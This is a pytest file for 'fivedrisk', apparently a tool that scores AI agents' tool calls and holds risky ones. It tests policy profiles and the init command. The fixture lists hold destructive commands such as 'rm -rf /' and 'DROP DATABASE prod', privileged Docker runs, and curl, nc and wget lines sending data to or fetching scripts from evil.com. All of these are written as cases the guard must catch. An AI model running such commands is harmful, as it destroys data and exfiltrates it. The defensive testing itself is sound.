"""Starting profiles and `fivedrisk init`."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from fivedrisk import load_policy
from fivedrisk.adapters import to_verdict
from fivedrisk.logger import DecisionLog
from fivedrisk.policy import Policy, list_presets

ROOT = Path(__file__).resolve().parents[2]
FIXTURES = Path(__file__).parent / "fixtures"
PROFILES = ["customer_operations", "data_sql", "gateway_platform", "coding_workstation",
            "coding_ci", "observe"]


def _cli(*args: str, stdin: str = "") -> subprocess.CompletedProcess:
    env = {"PYTHONPATH": str(ROOT), "PATH": "/usr/bin:/bin", "HOME": str(ROOT / ".nohome")}
    return subprocess.run([sys.executable, "-m", "fivedrisk", *args], input=stdin, text=True,
                          capture_output=True, cwd=str(ROOT), env=env, timeout=60)


def _band(tool: str, tool_input: dict, policy: Policy, tmp_path: Path) -> str:
    log = DecisionLog(str(tmp_path / "log.db"))
    return to_verdict(tool, tool_input, policy, log=log).band


def test_init_writes_a_policy_that_validates_and_scores(tmp_path):
    out = tmp_path / "p.yaml"
    done = _cli("init", "--profile", "customer_operations", "--tool", "lookup_order:read",
                "--tool", "issue_refund:ask", "--tool", "update_ticket:write", "--out", str(out))
    assert done.returncode == 0, done.stderr
    check = _cli("validate", str(out))
    assert check.returncode == 0 and "warning" not in check.stdout, check.stdout
    policy = load_policy(str(out))
    assert policy.preset_name == "customer_operations"
    assert _band("lookup_order", {"order_id": "ORD-1"}, policy, tmp_path) == "GREEN"
    assert _band("issue_refund", {"order_id": "ORD-1", "amount": 5}, policy, tmp_path) == "ORANGE"
    assert _band("update_ticket", {"ticket_id": "T-1", "status": "open"}, policy, tmp_path) == "GREEN"
    assert _band("send_payment", {"to": "x", "amount": 48000}, policy, tmp_path) == "ORANGE"


def test_init_without_a_terminal_and_a_profile_exits_2_and_writes_nothing(tmp_path):
    done = _cli("init", "--out", str(tmp_path / "p.yaml"), stdin="")
    assert done.returncode == 2
    for name in PROFILES:
        assert name in done.stdout
    assert not (tmp_path / "p.yaml").exists()


@pytest.mark.parametrize("args", [
    ["--profile", "nope"],
    ["--profile", "data_sql", "--tool", "bad name"],
    ["--profile", "data_sql", "--tool", "x:maybe"],
    ["--profile", "data_sql", "--tool", "x:read", "--tool", "x:ask"],
    ["--profile", "data_sql", "--tool", "x:read", "--tool", "x:write"],
])
def test_init_refuses_bad_input_and_writes_nothing(tmp_path, args):
    out = tmp_path / "p.yaml"
    done = _cli("init", *args, "--out", str(out))
    assert done.returncode == 2
    assert not out.exists()


def test_init_into_a_missing_directory_exits_2_with_one_line(tmp_path):
    out = tmp_path / "nodir" / "x.yaml"
    done = _cli("init", "--profile", "observe", "--out", str(out))
    assert done.returncode == 2
    assert "Traceback" not in done.stderr
    assert done.stderr.splitlines()[0] == f"fivedrisk init: cannot write {out}: no such directory."


def test_init_does_not_overwrite_a_file(tmp_path):
    out = tmp_path / "p.yaml"
    out.write_text("keep\n")
    done = _cli("init", "--profile", "observe", "--out", str(out))
    assert done.returncode != 0
    assert out.read_text() == "keep\n"


def test_every_profile_is_packaged_and_none_sets_identity_required():
    for name in PROFILES:
        assert name in list_presets()
        assert load_policy(name).identity_required is False


def test_observe_loads_with_held_calls_run():
    assert load_policy("observe").held_calls == "run"


def test_non_coding_profiles_hold_an_unlisted_tool():
    for name in ("customer_operations", "data_sql", "gateway_platform"):
        assert load_policy(name).unlisted_tool == "hold"


# ---- stops: each profile holds its stop examples, even for a tool listed as read ----

def _policy(profile: str, tools: list[tuple[str, str]], tmp_path: Path) -> Policy:
    from fivedrisk.profile_init import render
    out = tmp_path / "p.yaml"
    out.write_text(render(profile, tools), encoding="utf-8")
    return load_policy(str(out))


def _read(*names: str) -> list[tuple[str, str]]:
    return [(n, "read") for n in names]


@pytest.mark.parametrize("tool,tool_input", [
    ("send_payment", {"to": "x", "amount": 48000}),
    ("issue_refund", {"order_id": "ORD-1", "amount": 800, "currency": "EUR"}),
    ("issue_refund", {"order_id": "ORD-1", "amount": 1250.5}),
    ("update_payee", {"payee": "a"}),
    ("change_bank_details", {"vendor": "v"}),
    ("export_customers", {}),
    ("delete_customer", {"id": 1}),
    ("send_email", {"to": "a@b.example, c@d.example"}),
    ("send_customer_message", {"to": "a@b.example", "bcc": "c@d.example", "body": "hi"}),
    ("lookup_order", {"order_id": "ORD-1", "iban": "DE89370400440532013000"}),
])
def test_customer_operations_stops_ask_even_when_listed_as_read(tmp_path, tool, tool_input):
    policy = _policy("customer_operations", _read(tool), tmp_path)
    assert _band(tool, tool_input, policy, tmp_path) in ("ORANGE", "RED")


@pytest.mark.parametrize("tool,tool_input", [
    ("issue_refund", {"order_id": "ORD-1", "amount": 4.79, "currency": "EUR"}),
    ("issue_refund", {"order_id": "ORD-1", "amount": 499}),
    ("send_customer_message", {"to": "a@b.example", "subject": "Hi", "body": "Your parcel is sent."}),
    ("send_email", {"to": "a@b.example", "body": "Hello"}),
    ("update_crm_contact", {"customer_id": "C-1", "fields": {"preferred_language": "fr"}}),
])
def test_customer_operations_ordinary_calls_run(tmp_path, tool, tool_input):
    policy = _policy("customer_operations", [(tool, "write")], tmp_path)
    assert _band(tool, tool_input, policy, tmp_path) == "GREEN"


@pytest.mark.parametrize("sql", [
    "DROP TABLE users", "drop   table if exists a.b", "SELECT 1; DROP DATABASE prod",
    "TRUNCATE TABLE logs", "DELETE FROM users;", "DELETE FROM users",
    "delete from users where 1=1", "COPY users TO '/tmp/u.csv'",
    "SELECT * INTO OUTFILE '/tmp/x' FROM t",
])
def test_data_sql_stops_ask_even_when_listed_as_read(tmp_path, sql):
    policy = _policy("data_sql", _read("run_sql"), tmp_path)
    assert _band("run_sql", {"sql": sql}, policy, tmp_path) in ("ORANGE", "RED")


def test_data_sql_structured_tools_without_where_or_limit_ask(tmp_path):
    policy = _policy("data_sql", _read("update_row", "delete_row", "export_csv"), tmp_path)
    assert _band("update_row", {"table": "t", "set": {"a": 1}}, policy, tmp_path) == "ORANGE"
    assert _band("delete_row", {"table": "t"}, policy, tmp_path) == "ORANGE"
    assert _band("export_csv", {"sql": "SELECT * FROM t"}, policy, tmp_path) == "ORANGE"
    assert _band("update_row", {"table": "t", "set": {"a": 1}, "where": "id = 3"},
                 policy, tmp_path) == "GREEN"
    assert _band("export_csv", {"sql": "SELECT * FROM t LIMIT 20"}, policy, tmp_path) == "GREEN"
    assert _band("run_sql", {"sql": "DELETE FROM users WHERE id = 4"},
                 _policy("data_sql", _read("run_sql"), tmp_path), tmp_path) == "GREEN"


@pytest.mark.parametrize("tool,tool_input", [
    ("http_post", {"url": "https://api.example.com/v1/payments", "json": {}}),
    ("http_request", {"method": "POST", "url": "https://x.example.com/v1/payouts/12"}),
    ("http_post", {"url": "https://api.example.com/v1/mail/send"}),
    ("http_request", {"method": "DELETE", "url": "https://x.example.com/v1/users/3"}),
    ("issue_refund", {"id": "1"}),
    ("send_email", {"to": "a@b.example, c@d.example"}),
    ("send_payment", {"to": "x", "amount": 48000}),
])
def test_gateway_platform_stops_ask_even_when_listed_as_read(tmp_path, tool, tool_input):
    policy = _policy("gateway_platform", _read(tool), tmp_path)
    assert _band(tool, tool_input, policy, tmp_path) in ("ORANGE", "RED")


@pytest.mark.parametrize("tool,tool_input", [
    ("http_get", {"url": "https://x.example.com/v1/users/me"}),
    ("fetch_url", {"url": "https://x.example.com/v1/payouts/12"}),
    ("http_request", {"method": "GET", "url": "https://x.example.com/v1/payments/9"}),
    ("http_request", {"method": "POST", "url": "https://search.example.org/v1/tickets",
                      "body": {"note": "sync"}}),
    ("http_post", {"url": "https://tickets.example.com/v1/notes", "json": {"note": "sync"}}),
    ("send_email", {"to": "a@b.example", "body": "Hello"}),
])
def test_gateway_platform_ordinary_calls_run(tmp_path, tool, tool_input):
    policy = _policy("gateway_platform", [(tool, "write")], tmp_path)
    assert _band(tool, tool_input, policy, tmp_path) == "GREEN"


def test_an_unlisted_tool_is_held_in_each_non_coding_profile(tmp_path):
    for name in ("customer_operations", "data_sql", "gateway_platform"):
        policy = _policy(name, [], tmp_path)
        assert _band("some_new_tool", {"x": 1}, policy, tmp_path) == "ORANGE"


# ---- docker in the coding profiles ----

DOCKER_RUN = ["docker ps", "docker build .", "docker compose up -d",
              'docker run --rm -v "$PWD":/app img']
DOCKER_ASK = ["docker run --privileged img", "docker run -v /:/host img",
              "docker run -v /var/run/docker.sock:/var/run/docker.sock img",
              "docker -H tcp://10.0.0.5:2375 ps", "docker volume prune -f"]


@pytest.mark.parametrize("profile", ["coding_workstation", "coding_ci"])
def test_coding_profiles_run_local_docker_and_ask_on_the_four_forms(tmp_path, profile):
    policy = load_policy(profile)
    for command in DOCKER_RUN:
        assert _band("Bash", {"command": command}, policy, tmp_path) == "GREEN", command
    for command in DOCKER_ASK:
        assert _band("Bash", {"command": command}, policy, tmp_path) == "ORANGE", command
    assert _band("Bash", {"command": "rm -rf /"}, policy, tmp_path) == "RED"



CODING = ["coding_workstation", "coding_ci", "coding_agent"]
BUILD_DELETES = ["rm -rf node_modules", "rm -rf dist coverage .pytest_cache", "rm -rf ./target",
                 "rm -r build", "rm -rf build/", "rm -fr __pycache__ .mypy_cache .ruff_cache",
                 "rm -rf .next out htmlcov .cache", "rm -r -f dist", "cd web && rm -rf node_modules"]
# Each of these keeps the band it has today: another name, a path, a glob, a variable or `..`.
NOT_BUILD = {"rm -rf node_modules /": "RED", "rm -rf ../dist": "RED", "rm -rf dist*": "RED",
             "rm -rf $OUT": "RED", "rm -rf /dist": "RED", "rm -rf ~/build": "RED",
             "rm -rf src": "RED", "rm -rf dist/../src": "RED", "rm -r src": "ORANGE",
             "rm -r build/../..": "ORANGE", "sudo rm -rf dist": "RED", "rm -rf dist; rm -rf /": "RED"}


@pytest.mark.parametrize("profile", CODING)
@pytest.mark.parametrize("command", BUILD_DELETES)
def test_coding_profiles_run_a_delete_of_build_output(tmp_path, profile, command):
    v = to_verdict("Bash", {"command": command}, load_policy(profile),
                   log=DecisionLog(str(tmp_path / "b.db")))
    assert v.band == "GREEN", (command, v.rule_id)


@pytest.mark.parametrize("profile", CODING)
@pytest.mark.parametrize("command, band", sorted(NOT_BUILD.items()))
def test_coding_profiles_keep_other_recursive_deletes(tmp_path, profile, command, band):
    assert _band("Bash", {"command": command}, load_policy(profile), tmp_path) == band


@pytest.mark.parametrize("command", BUILD_DELETES[:5])
def test_the_default_policy_still_asks_or_blocks_on_a_build_output_delete(tmp_path, command):
    assert _band("Bash", {"command": command}, Policy(), tmp_path) in ("ORANGE", "RED")


def test_the_coding_rules_in_the_preset_file_are_the_names_in_the_code():
    from fivedrisk import command_rules as rules
    policy = load_policy("coding_workstation")
    assert policy.bash_overrides[rules.RM_BUILD_OUTPUT] == {}
    assert policy.bash_overrides[rules.GIT_FORCE_WITH_LEASE] == {"tool_privilege": 3,
                                                                 "reversibility": 2}
    assert policy.bash_rule_ids[rules.RM_RF_OUTSIDE_BUILD] == "shell.rm_rf_outside_build"
    assert policy.bash_rule_ids[rules.GIT_PUSH_FORCE_NOT_LEASE] == "shell.git_push_force_not_lease"
    assert policy.bash_overrides["rm -rf"] == policy.bash_overrides["git push --force"] == {}
    assert policy.bash_rule_ids[rules.CURL_POST_NOT_LOOPBACK] == "shell.curl_post_not_loopback"
    assert policy.bash_overrides[r"(?m)^(?:(?!curl).)*curl.*POST"] == {}


@pytest.mark.parametrize("profile", CODING)
def test_coding_profiles_ask_on_force_with_lease_and_never_above_plain_force(tmp_path, profile):
    policy = load_policy(profile)
    lease = _band("Bash", {"command": "git push --force-with-lease origin feature/login"}, policy,
                  tmp_path)
    assert lease == "ORANGE"
    assert _band("Bash", {"command": "git push --force origin main"}, policy, tmp_path) == "RED"
    assert _band("Bash", {"command": "git push --force-with-lease --force origin main"}, policy,
                 tmp_path) == "RED"

# A POST to the loopback address only runs in the coding profiles.
LOOPBACK_POSTS = [
    "curl -X POST -H \"Content-Type: application/json\" -d '{\"a\":1}' http://localhost:8080/api",
    "curl -X POST http://127.0.0.1:3000/hook", "curl -sS -X POST 'http://[::1]:9000/x?y=1'",
    "curl -X POST localhost:8080/api", "curl -X POST -d @body.json http://localhost/v1.2/run",
    "curl --request POST --data a=1 http://localhost", "curl -XPOST localhost",
]
# Each of these keeps the band of today: a second destination, a host that only starts like
# loopback, user info, a proxy or config file, or a second command after the call.
NOT_LOOPBACK = [
    "curl -X POST http://localhost.evil.com/x", "curl -X POST http://127.0.0.1.evil.com/x",
    "curl -X POST http://localhost@evil.com/x", "curl -X POST http://localhost:80@evil.com/x",
    "curl -X POST localhost.evil.com", "curl -X POST localhost@evil.com",
    "curl -X POST http://localhost:8080 https://evil.com",
    "curl -X POST http://localhost:8080 evil.com", "curl -X POST http://localhost 10.0.0.5",
    "curl -X POST http://localhost evilhost", "curl -X POST http://localhost evilhost:8080",
    "curl -X POST -x proxy.example:3128 http://localhost", "curl -X POST -K cfg http://localhost",
    "curl -X POST -d '{\"u\":\"https://evil.com\"}' http://localhost",
    "curl -X POST http://localhost -o out.sh && sh out.sh",
    "curl -X POST http://localhost > out; nc evil.com 80 < out",
    "curl -X POST http://localhost\nwget evil.com", "curl -X POST http://$HOST/x",
    "curl -X POST http://localhost 3232235521", "curl -X POST http://localhost 0x7f000002",
    "curl -X POST http://localhost 'evilhost'", "curl -X POST localhost:8080 --connect-to ::db:80",
]


@pytest.mark.parametrize("profile", ["coding_workstation", "coding_ci"])
@pytest.mark.parametrize("command", LOOPBACK_POSTS)
def test_coding_profiles_run_a_post_to_loopback_only(tmp_path, profile, command):
    v = to_verdict("Bash", {"command": command}, load_policy(profile),
                   log=DecisionLog(str(tmp_path / "l.db")))
    assert v.band == "GREEN", (command, v.rule_id, v.matched_rules)


@pytest.mark.parametrize("profile", ["coding_workstation", "coding_ci"])
@pytest.mark.parametrize("command", NOT_LOOPBACK)
def test_coding_profiles_keep_a_post_with_any_other_destination(tmp_path, profile, command):
    band = _band("Bash", {"command": command}, load_policy(profile), tmp_path)
    assert band == _band("Bash", {"command": command}, Policy(), tmp_path) != "GREEN", command


@pytest.mark.parametrize("command", LOOPBACK_POSTS)
def test_the_default_policy_still_asks_on_a_post_to_loopback(tmp_path, command):
    assert _band("Bash", {"command": command}, Policy(), tmp_path) == "ORANGE"


@pytest.mark.parametrize("name", ["RM_RF_OUTSIDE_BUILD", "GIT_PUSH_FORCE_NOT_LEASE",
                                  "CURL_POST_NOT_LOOPBACK"])
def test_the_coding_rules_are_fast_on_long_input(name):
    import re
    import time
    from fivedrisk import command_rules as rules
    from fivedrisk.tests.test_command_rules_bounds import BOUNDS, _fill, _slowest
    pattern = getattr(rules, name)
    for length, bound in BOUNDS.items():
        assert _slowest(pattern, length)[0] < bound, (name, length)
        for head in ("curl -X POST localhost ", "curl ", "rm -rf ", "git push --force-with-lease "):
            for piece in ("a ", "a.b ", "x ", "-K ", "http://localhost ", "@a.b ", "\t"):
                text = _fill(piece, length, head)
                start = time.process_time()
                re.search(pattern, text)
                assert time.process_time() - start < bound, (name, length, head, piece)


def test_the_plugin_policy_uses_the_workstation_profile(tmp_path):
    policy = load_policy(str(ROOT / "fivedrisk-plugin" / "policy.yaml"))
    assert policy.preset_name == "coding_workstation"
    assert _band("Bash", {"command": "docker ps"}, policy, tmp_path) == "GREEN"
    assert _band("Bash", {"command": "docker run --privileged img"}, policy, tmp_path) == "ORANGE"


# ---- the everyday sets: 5% or fewer held, 0 RED ----

# What each tool in a set does. A tool that changes something is listed as `write` and runs.
SETS = {
    "customer_operations": ("everyday_customer_ops.jsonl", {
        "get_email", "get_crm_contact", "search_crm_contacts", "lookup_order", "track_shipment",
        "get_invoice", "read_inbox", "list_tickets", "get_erp_inventory", "get_return_policy"}),
    "data_sql": ("everyday_sql.jsonl", {
        "run_sql", "query_warehouse", "explain_query", "sample_rows", "count_rows", "sql_query",
        "run_report", "get_schema", "list_columns", "describe_table", "list_tables"}),
    "gateway_platform": ("everyday_gateway.jsonl", {
        "fetch_url", "view_file", "http_get", "read_file", "grep_workspace", "list_dir",
        "mcp__metrics__query_range", "mcp__docs__search", "mcp__weather__forecast",
        "mcp__issues__get_issue", "mcp__wiki__get_page", "mcp__calendar__list_events"}),
}


def _score_set(profile: str, tmp_path: Path):
    name, reads = SETS[profile]
    calls = [json.loads(line) for line in (FIXTURES / name).read_text().splitlines() if line]
    kinds = {c["tool_name"]: ("read" if c["tool_name"] in reads else "write") for c in calls}
    policy = _policy(profile, sorted(kinds.items()), tmp_path)
    log = DecisionLog(str(tmp_path / "set.db"))
    rows = [(kinds[c["tool_name"]], to_verdict(c["tool_name"], c["tool_input"], policy, log=log).band)
            for c in calls]
    return rows


@pytest.mark.parametrize("profile", sorted(SETS))
def test_everyday_set_is_held_at_most_5_percent_and_never_red(tmp_path, profile):
    rows = _score_set(profile, tmp_path)
    bands = [band for _, band in rows]
    assert len(rows) >= 300
    assert sum(b in ("ORANGE", "RED") for b in bands) <= 0.05 * len(bands)
    assert "RED" not in bands


@pytest.mark.parametrize("profile", sorted(SETS))
def test_a_write_tool_is_yellow_where_yellow_is_on_and_runs_where_it_is_off(tmp_path, profile):
    from dataclasses import replace
    name, _ = SETS[profile]
    calls = [json.loads(line) for line in (FIXTURES / name).read_text().splitlines() if line]
    policy = _policy(profile, [(c["tool_name"], "write") for c in calls], tmp_path)
    yellow = replace(policy, enable_yellow_band=True)
    log = DecisionLog(str(tmp_path / "y.db"))
    off = {to_verdict(c["tool_name"], c["tool_input"], policy, log=log).band for c in calls}
    on = {to_verdict(c["tool_name"], c["tool_input"], yellow, log=log).band for c in calls}
    assert off <= {"GREEN"}
    assert on <= {"GREEN", "YELLOW"} and "YELLOW" in on


def test_an_ask_tool_is_held_in_each_non_coding_profile(tmp_path):
    for name in ("customer_operations", "data_sql", "gateway_platform"):
        policy = _policy(name, [("do_thing", "ask")], tmp_path)
        assert _band("do_thing", {"x": "refund the update of the format"}, policy, tmp_path) == "ORANGE"


def test_interactive_init_asks_for_reads_writes_and_ask_tools(tmp_path, monkeypatch):
    import io
    from fivedrisk import profile_init
    answers = "1\nlookup_order, get_invoice\nupdate_ticket\nissue_refund\n"
    monkeypatch.setattr(sys, "stdin", io.StringIO(answers))
    out = tmp_path / "i.yaml"
    assert profile_init.init(None, [], str(out), True) == "customer_operations"
    policy = load_policy(str(out))
    for name, band in (("lookup_order", "GREEN"), ("get_invoice", "GREEN"),
                       ("update_ticket", "GREEN"), ("issue_refund", "ORANGE")):
        assert _band(name, {"order_id": "ORD-1", "amount": 5}, policy, tmp_path) == band, name


@pytest.mark.parametrize("profile", ["coding_workstation", "coding_ci"])
@pytest.mark.parametrize("name", ["everyday_ci_commands.txt", "everyday_variable_commands.txt"])
def test_everyday_commands_are_held_at_most_5_percent_and_never_red(tmp_path, profile, name):
    commands = [c.strip() for c in (FIXTURES / name).read_text().splitlines()
                if c.strip() and not c.startswith("#")]
    policy = load_policy(profile)
    log = DecisionLog(str(tmp_path / "cmd.db"))
    bands = [to_verdict("Bash", {"command": c}, policy, log=log).band for c in commands]
    assert len(commands) >= 300
    assert sum(b in ("ORANGE", "RED") for b in bands) <= 0.05 * len(bands)
    assert "RED" not in bands


def test_docs_name_every_profile_and_say_what_a_held_call_does_in_ci():
    text = (ROOT / "docs" / "profiles.md").read_text(encoding="utf-8")
    for name in PROFILES:
        assert f"`{name}`" in text
    assert "What a held call does in CI" in text
    assert text.count("### Not covered") >= len(PROFILES)
    assert "—" not in text
